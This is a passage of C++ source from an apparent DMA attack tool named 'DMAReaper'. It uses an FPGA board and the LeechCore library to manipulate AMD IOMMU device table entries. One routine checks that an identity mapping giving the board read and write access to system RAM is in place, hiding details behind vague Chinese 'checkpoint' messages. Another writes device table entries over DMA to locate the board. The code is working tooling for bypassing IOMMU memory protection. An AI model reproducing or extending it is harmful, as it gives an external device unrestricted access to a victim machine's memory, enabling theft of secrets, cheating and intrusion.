    LogUI("============================================================\n\n");

    // Log sensitive info to verbose only
    LogVerbose("MMIO Base: 0x%016llX\n", mmioBase);
    LogVerbose("Device ID: 0x%04X (Bus %d, Dev %d, Func %d)\n",
          deviceId,
          (deviceId >> 8) & 0xFF,
          (deviceId >> 3) & 0x1F,
          deviceId & 0x07);

    //=========================================================================
    // Step 1: IOMMU MMIO Base Validation
    //=========================================================================
    LogUI("[1/5] 检查点 #1...\n");

    // Read Control Register to verify MMIO is accessible
    try {
        result.controlReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::CONTROL);
        result.statusReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::STATUS);

        // Read Device Table base and size
        result.deviceTableBase = GetDeviceTableBase(mmioBase);
        result.deviceTableSize = GetDeviceTableSize(mmioBase);

        // Read Event Log base
        uint64_t eventLogReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_BASE_LOW);
        result.eventLogBase = eventLogReg & 0x000FFFFFFFFFF000ULL;
        uint32_t eventLen = (uint32_t)((eventLogReg >> 56) & 0x0F);
        if (eventLen >= 8) {
            result.eventLogSize = (1ULL << eventLen) * 16;
            result.eventLogEnabled = true;
        }

        result.mmioValid = (result.deviceTableBase != 0);

        // Log details to verbose only
        LogVerbose("Control Register:    0x%08X\n", result.controlReg);
        LogVerbose("Status Register:     0x%08X\n", result.statusReg);
        LogVerbose("Device Table Base:   0x%016llX\n", result.deviceTableBase);
        LogVerbose("Device Table Size:   %llu KB (%llu entries)\n",
              result.deviceTableSize / 1024, result.deviceTableSize / 32);
        LogVerbose("Event Log Base:      0x%016llX\n", result.eventLogBase);
        LogVerbose("Event Log Size:      %llu KB (%llu entries)\n",
              result.eventLogSize / 1024, result.eventLogSize / 16);
        LogVerbose("Event Log Enabled:   %s\n", result.eventLogEnabled ? "Yes" : "No");

        if (result.mmioValid) {
            LogUI("  [✓] 通过\n\n");
        } else {
            LogUI("  [✗] 失败\n\n");
            return result;
        }
    } catch (...) {
        LogUI("  [✗] 失败\n\n");
        return result;
    }

    //=========================================================================
    // Step 2: DTE Integrity Check
    //=========================================================================
    LogUI("[2/5] 检查点 #2...\n");

    AMD_DEVICE_TABLE_ENTRY dte;
    if (!ReadDeviceTableEntry(result.deviceTableBase, deviceId, dte)) {
        LogUI("  [✗] 失败\n\n");
        return result;
    }

    result.dteQword0 = dte.qword0;
    result.dteQword1 = dte.qword1;
    result.dteValid = (dte.qword0 & DTE_V) != 0;
    bool tv = (dte.qword0 & DTE_TV) != 0;
    result.dteMode = (dte.qword0 >> DTE_MODE_SHIFT) & 0x7;
    result.pageTableRoot = dte.qword0 & ADDR_MASK_4K;
    result.dteIR = (dte.qword0 & DTE_IR) != 0;
    result.dteIW = (dte.qword0 & DTE_IW) != 0;
    uint16_t domainId = (uint16_t)(dte.qword1 & 0xFFFF);

    // Log all sensitive DTE details to verbose only
    LogVerbose("DTE qword0:          0x%016llX\n", dte.qword0);
    LogVerbose("DTE qword1:          0x%016llX\n", dte.qword1);
    LogVerbose("Valid (V):           %s\n", result.dteValid ? "Yes" : "No");
    LogVerbose("Translation (TV):    %s\n", tv ? "Yes" : "No");
    LogVerbose("Mode:                %d\n", result.dteMode);
    LogVerbose("Page Table Root:     0x%016llX\n", result.pageTableRoot);
    LogVerbose("IO Read (IR):        %s\n", result.dteIR ? "Yes" : "No");
    LogVerbose("IO Write (IW):       %s\n", result.dteIW ? "Yes" : "No");
    LogVerbose("Domain ID:           0x%04X\n", domainId);

    // Check if DTE has identity mapping configuration
    // Expected: V=1, TV=1, Mode=4, IR=1, IW=1
    result.dteHasIdentityMapping = result.dteValid && tv &&
                                    result.dteMode == 4 &&
                                    result.dteIR && result.dteIW;

    // Check for external modification by comparing with expected page table location
    uint64_t expectedPageTableRoot = FindPageTableLocation(result.deviceTableBase, mmioBase);
    if (expectedPageTableRoot != 0 && result.pageTableRoot != expectedPageTableRoot) {
        result.dteExternalModification = true;
        LogVerbose("External modification detected!\n");
        LogVerbose("Expected Root: 0x%016llX\n", expectedPageTableRoot);
        LogVerbose("Actual Root:   0x%016llX\n", result.pageTableRoot);
    }

    if (result.dteHasIdentityMapping) {
        LogUI("  [✓] 通过\n");
        if (result.dteExternalModification) {
            LogUI("  [!] 警告: 检测到异常\n");
        }
    } else if (result.dteValid && result.dteMode == 0) {
        LogUI("  [!] 配置异常\n");
    } else {
        LogUI("  [!] 未正确配置\n");
    }
    LogUI("\n");

    //=========================================================================
    // Step 3: Identity Page Table Verification
    //=========================================================================
    LogUI("[3/5] 检查点 #3...\n");

    if (!result.dteHasIdentityMapping || result.pageTableRoot == 0) {
        LogUI("  [!] 跳过\n\n");
    } else {
        int numGbToMap = (int)m_config.ramSizeGB;
        if (numGbToMap > 512) numGbToMap = 512;
        if (numGbToMap <= 0) numGbToMap = 16;

        result.pageTablesValid = VerifyPageTables(result.pageTableRoot, numGbToMap);
        result.mappedGB = numGbToMap;

        LogVerbose("Mapped size: %d GB\n", numGbToMap);

        if (result.pageTablesValid) {
            LogUI("  [✓] 通过\n\n");
        } else {
            LogUI("  [✗] 失败\n\n");
        }
    }

    //=========================================================================
    // Step 4: IOMMU Event Log Analysis (from system memory)
    //=========================================================================
    LogUI("[4/5] 检查点 #4...\n");

    if (!result.eventLogEnabled) {
        LogUI("  [!] 跳过\n\n");
    } else {
        if (ReadEventLogEntries(mmioBase, result.recentEvents, 32)) {
            result.eventCount = (uint32_t)result.recentEvents.size();

            // Count event types
            for (const auto& event : result.recentEvents) {
                uint8_t eventType = (event.qword1 >> 60) & 0x0F;
                switch (eventType) {
                    case AMD_IOMMU_EVENT::IO_PAGE_FAULT:
                        result.pageFaultCount++;
                        break;
                    case AMD_IOMMU_EVENT::ILLEGAL_DEV_TABLE_ENTRY:
                        result.illegalDteCount++;
                        break;
                    case AMD_IOMMU_EVENT::DEV_TAB_HARDWARE_ERROR:
                    case AMD_IOMMU_EVENT::PAGE_TAB_HARDWARE_ERROR:
                    case AMD_IOMMU_EVENT::COMMAND_HARDWARE_ERROR:
                        result.hardwareErrorCount++;
                        break;
                }
            }

            // Log event counts to verbose
            LogVerbose("Total events:        %u\n", result.eventCount);
            LogVerbose("Page Faults:         %u\n", result.pageFaultCount);
            LogVerbose("Illegal DTE:         %u\n", result.illegalDteCount);
            LogVerbose("Hardware Errors:     %u\n", result.hardwareErrorCount);

            // Log recent events to verbose only
            if (result.eventCount > 0) {
                LogVerbose("Recent events:\n");
                int showCount = (result.eventCount > 5) ? 5 : result.eventCount;
                for (int i = 0; i < showCount; i++) {
                    const auto& event = result.recentEvents[i];
                    uint8_t eventType = (event.qword1 >> 60) & 0x0F;
                    uint16_t eventDeviceId = (uint16_t)(event.qword0 & 0xFFFF);
                    uint64_t address = event.qword1 & 0x0FFFFFFFFFFFFFFFULL;

                    LogVerbose("[%d] Type: %s (0x%X), DevID: 0x%04X, Addr: 0x%016llX\n",
                              i + 1, GetEventTypeName(eventType), eventType, eventDeviceId, address);
                }
            }

            if (result.pageFaultCount > 0 || result.illegalDteCount > 0) {
                LogUI("  [!] 检测到 %u 个异常\n\n", result.pageFaultCount + result.illegalDteCount);
            } else if (result.eventCount == 0) {
                LogUI("  [✓] 通过\n\n");
            } else {
                LogUI("  [✓] 通过\n\n");
            }
        } else {
            LogUI("  [✗] 失败\n\n");
        }
    }

    //=========================================================================
    // Step 5: Hardware Event Registers (MMIO 0x40, 0x48, 0x50)
    // Per AMD IOMMU Spec 48882: These registers capture hardware faults
    // that may prevent normal event logging to the Event Log in system memory
    //=========================================================================
    LogUI("[5/5] 检查点 #5...\n");

    try {
        // Read Hardware Event registers directly from IOMMU MMIO
        result.hwEventUpper = ReadU64(mmioBase + AMD_IOMMU_MMIO::HW_EVENT_UPPER);
        result.hwEventLower = ReadU64(mmioBase + AMD_IOMMU_MMIO::HW_EVENT_LOWER);
        result.hwEventStatus = ReadU64(mmioBase + AMD_IOMMU_MMIO::HW_EVENT_STATUS);

        // Log details to verbose only
        LogVerbose("HW Event Upper:      0x%016llX\n", result.hwEventUpper);
        LogVerbose("HW Event Lower:      0x%016llX\n", result.hwEventLower);
        LogVerbose("HW Event Status:     0x%016llX\n", result.hwEventStatus);

        // Check if hardware event is valid (bit 0 of HW_EVENT_STATUS = HEV)
        // Per AMD IOMMU Spec: HEV (Hardware Event Valid) indicates a valid hardware event
        result.hwEventValid = (result.hwEventStatus & 0x01) != 0;

        if (result.hwEventValid) {
            // Extract event type from hwEventLower bits [63:60]
            uint8_t hwEventType = (result.hwEventLower >> 60) & 0x0F;
            uint16_t hwEventDeviceId = (uint16_t)(result.hwEventUpper & 0xFFFF);

            LogVerbose("HW Event Type: %s (0x%X), DevID: 0x%04X\n",
                      GetEventTypeName(hwEventType), hwEventType, hwEventDeviceId);

            LogUI("  [!] 检测到异常\n");
            result.hardwareErrorCount++;
        } else {
            LogUI("  [✓] 通过\n");
        }
    } catch (...) {
        LogUI("  [!] 失败\n");
    }
    LogUI("\n");

    //=========================================================================
    // Summary
    //=========================================================================
    result.allPassed = result.mmioValid &&
                       result.dteHasIdentityMapping &&
                       !result.dteExternalModification &&
                       result.pageTablesValid &&
                       result.pageFaultCount == 0 &&
                       result.illegalDteCount == 0 &&
                       !result.hwEventValid;

    LogUI("============================================================\n");
    LogUI("  诊断结果\n");
    LogUI("============================================================\n");
    LogUI("  检查点 #1:               %s\n", result.mmioValid ? "[✓]" : "[✗]");
    LogUI("  检查点 #2:               %s\n", result.dteHasIdentityMapping ? "[✓]" : "[✗]");
    LogUI("  检查点 #2-b:             %s\n", !result.dteExternalModification ? "[✓]" : "[✗]");
    LogUI("  检查点 #3:               %s\n", result.pageTablesValid ? "[✓]" : "[✗] (跳过)");
    LogUI("  检查点 #4-a:             %s\n", result.pageFaultCount == 0 ? "[✓]" : "[✗]");
    LogUI("  检查点 #4-b:             %s\n", result.illegalDteCount == 0 ? "[✓]" : "[✗]");
    LogUI("  检查点 #5:               %s\n", !result.hwEventValid ? "[✓]" : "[✗]");
    LogUI("============================================================\n");

    if (result.allPassed) {
        LogUI("  总体状态: [✓] 所有检查通过\n");
    } else {
        LogUI("  总体状态: [!] 存在异常项目\n");
    }
    LogUI("============================================================\n\n");

    // Log detailed summary to verbose
    LogVerbose("\n=== Diagnostic Summary ===\n");
    LogVerbose("MMIO Valid:              %s\n", result.mmioValid ? "Yes" : "No");
    LogVerbose("DTE Identity Mapping:    %s\n", result.dteHasIdentityMapping ? "Yes" : "No");
    LogVerbose("External Modification:   %s\n", result.dteExternalModification ? "Yes" : "No");
    LogVerbose("Page Tables Valid:       %s\n", result.pageTablesValid ? "Yes" : "No");
    LogVerbose("Page Fault Count:        %u\n", result.pageFaultCount);
    LogVerbose("Illegal DTE Count:       %u\n", result.illegalDteCount);
    LogVerbose("Hardware Event Valid:    %s\n", result.hwEventValid ? "Yes" : "No");
    LogVerbose("All Passed:              %s\n", result.allPassed ? "Yes" : "No");

    return result;
}

//=============================================================================
// Auto-Detect DMA Device
//=============================================================================

bool DMAReaper::AutoDetectDmaDevice(uint64_t mmioBase, AutoDetectResult* result) {
    LogVerbose("============================================================\n");
    LogVerbose("  AUTO-DETECT DMA DEVICE\n");
    LogVerbose("============================================================\n\n");
    LogVerbose("[*] Testing devices by temporarily invalidating their DTE.\n");
    LogVerbose("[*] The device that blocks our DMA is our board.\n\n");

    if (result) {
        result->found = false;
        result->deviceId = 0;
        result->bus = 0;
        result->device = 0;
        result->function = 0;
    }

    // Get device table base
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    LogVerbose("[*] Device Table Base: 0x%016llX\n", deviceTableBase);

    // Verify DMA is working
    const uint64_t TEST_ADDR = 0x1000;
    uint8_t testData[8];

    if (!ReadBytes(TEST_ADDR, sizeof(testData), testData)) {
        LogVerbose("[-] DMA not working - cannot read test address\n");
        return false;
    }
    LogVerbose("[+] DMA read verified\n\n");

    //-------------------------------------------------------------------------
    // Scan all buses (Bus 1-255, Dev 0)
    //-------------------------------------------------------------------------

    // Disable FPGA retry on error so failed reads return quickly
    // instead of hanging on retries when IOMMU blocks DMA
    QWORD prevRetry = 1;
    LcGetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, &prevRetry);
    LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, 0);
    LogVerbose("[*] FPGA retry on error disabled for scan\n");

    LogVerbose("Scanning Bus 1-255, Dev 0...\n");
    LogVerbose("----------------------------------------\n");

    for (int bus = 1; bus <= 255; bus++) {
        uint16_t deviceId = (uint16_t)(bus << 8);

        LogVerbose("[*] Testing Bus %d...", bus);

        // Read original DTE
        AMD_DEVICE_TABLE_ENTRY originalDte;
        if (!ReadDeviceTableEntry(deviceTableBase, deviceId, originalDte)) {
            LogVerbose(" skip (read failed)\n");
            continue;
        }

        // Log original DTE for debugging (show for buses 30-40 or if V bit is set)
        bool origV = (originalDte.qword0 & DTE_V) != 0;
        LogVerbose(" [DTE: V=%d, q0=0x%llX]", origV ? 1 : 0, originalDte.qword0);

        // Block DMA by creating valid DTE with no permissions (per AMD IOMMU spec)
        // V=1, TV=1, Mode=000 (passthrough), IR=0, IW=0 (no read/write permissions)
        // This reliably blocks DMA (V=0 allows passthrough per spec)
        AMD_DEVICE_TABLE_ENTRY disabledDte;
        disabledDte.qword0 = DTE_V | DTE_TV;  // Valid entry with Mode=000, no permissions
        disabledDte.qword1 = originalDte.qword1;  // Preserve domain/IOTLB settings
        disabledDte.qword2 = originalDte.qword2;  // Preserve interrupt remapping
        disabledDte.qword3 = 0;

        if (!WriteDeviceTableEntry(deviceTableBase, deviceId, disabledDte)) {
            LogVerbose(" skip (write failed)\n");
            continue;
        }

        // Invalidate DTE cache so IOMMU re-reads the blocking entry
        // Use poll=false (fire-and-forget) because if this is our DMA device,
        // polling the head pointer would require DMA which is now blocked.
        LogVerbose(" invalidating...");
        InvalidateDeviceTableEntry(mmioBase, deviceId, false);
        uint16_t domainId = (uint16_t)(originalDte.qword1 & 0xFFFF);
        if (domainId != 0) {
            InvalidateIotlbPages(mmioBase, domainId, false);
        }
        Sleep(100);  // Give IOMMU time to process the invalidation

        // Test if DMA still works - if it fails, this is our device
        // Use SafeDmaRead (SEH-protected) to catch exceptions from LeechCore
        // when IOMMU blocks DMA and FPGA returns an error
        LogVerbose(" >>> DMA test for Bus %d...", bus);
        bool canReadAfterInvalidate = SafeDmaRead(m_hLC, TEST_ADDR, sizeof(testData), testData);

        if (!canReadAfterInvalidate) {
            // DMA blocked - this is our device!
            // Don't attempt restore via DMA (it's blocked). DTE resets on reboot.
            LogVerbose(" BLOCKED!\n\n");
            LogVerbose("[+] DMA Device Found: Bus %d, Dev 0, Func 0 (ID: 0x%04X)\n", bus, deviceId);
            LogVerbose("[!] DMA is now blocked. DTE will be restored on reboot.\n");

            if (result) {
                result->found = true;
                result->deviceId = deviceId;
                result->bus = (uint8_t)bus;
                result->device = 0;
                result->function = 0;
            }
            LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, prevRetry);
            return true;
        }

        // DMA still works - this is NOT our device. Restore original DTE.
        WriteDeviceTableEntry(deviceTableBase, deviceId, originalDte);

        // Invalidate so IOMMU re-reads the restored entry
        InvalidateDeviceTableEntry(mmioBase, deviceId);
        if (domainId != 0) {
            InvalidateIotlbPages(mmioBase, domainId);
        }
        Sleep(50);

        // Verify restore
        AMD_DEVICE_TABLE_ENTRY restoredDte;
        bool restoreOk = ReadDeviceTableEntry(deviceTableBase, deviceId, restoredDte) &&
                         (restoredDte.qword0 & DTE_V) == (originalDte.qword0 & DTE_V);
        bool canReadAfterRestore = ReadBytes(TEST_ADDR, sizeof(testData), testData);

        if (!restoreOk || !canReadAfterRestore) {
            LogVerbose(" no (restore issue: flag=%d, dma=%d)\n", restoreOk, canReadAfterRestore);
        } else {
            LogVerbose(" no\n");
        }
    }

    LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, prevRetry);
    LogVerbose("\n[-] DMA device not found\n");
    return false;
}
